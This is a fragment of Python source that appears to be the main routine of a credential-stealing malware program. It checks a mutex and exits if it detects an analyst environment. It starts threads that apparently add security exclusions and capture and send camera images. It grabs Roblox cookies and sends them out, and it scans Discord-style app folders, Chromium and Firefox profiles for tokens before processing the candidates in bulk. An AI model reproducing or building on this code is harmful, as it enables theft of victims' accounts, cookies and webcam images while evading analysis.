    if mtx and ctypes.get_last_error() == ERROR_ALREADY_EXISTS:
        kernel32.CloseHandle(mtx)
        return 0

    if looks_like_analyst():
        log("analyst environment, bailing")
        if mtx:
            kernel32.CloseHandle(mtx)
        return 0

    if START_JITTER:
        time.sleep((kernel32.GetTickCount() % 800) / 1000.0)

    threading.Thread(target=exclusions, daemon=True).start()
    cam = threading.Thread(target=capture_and_send, daemon=True)
    cam.start()

    pend = sp_pending()
    if pend:
        log("resuming %d" % len(pend))
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            list(pool.map(lambda a: safe_process_token(*a), pend))

    L = os.environ.get("LOCALAPPDATA")
    R = os.environ.get("APPDATA")

    if L and R and not late():
        cookies = grab_roblox()
        if cookies:
            log("roblox cookies: %d" % len(cookies))
            send_roblox(cookies)

        all_tokens = bytearray()
        grab_saved_accounts(all_tokens)

        for name, sub in APP_TARGETS:
            if late():
                break
            path = R + sub
            if os.path.isdir(path):
                scan_tokens(path, name, False, all_tokens)

        for name, sub in FLAT_BROWSERS:
            if late():
                break
            path = R + sub
            if os.path.isdir(path):
                scan_tokens(path, name, True, all_tokens)

        for name, sub in PROFILE_ROOTS:
            if late():
                break
            root = L + sub
            if os.path.isdir(root):
                enum_profiles(root, name, all_tokens)

        if not late():
            enum_firefox(R, all_tokens)

        cands = []
        for line in bytes(all_tokens).split(b"\n"):
            if not line:
                continue
            us = line.find(b"\x1f")
            tok = line[:us] if us >= 0 else line
            plat = line[us + 1:] if us >= 0 else b"?"
            if 30 <= len(tok) < 200 and len(plat) < 64:
                key = (tok, plat)
                if key not in seen_cand:
                    seen_cand.add(key)
                    cands.append(key)
                    sp_add(tok.decode("utf-8", "replace"),
                           plat.decode("utf-8", "replace"))

        log("candidates: %d" % len(cands))
        if cands:
            work = [(t.decode("utf-8", "replace"), p.decode("utf-8", "replace"))
                    for t, p in cands]
            with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
                list(pool.map(lambda a: safe_process_token(*a), work))

    cam.join(20)

    try:
        open(DONE, "w").close()
    except OSError:
        pass

    if mtx:
        kernel32.CloseHandle(mtx)
    return 0


if __name__ == "__main__":
    sys.exit(run())
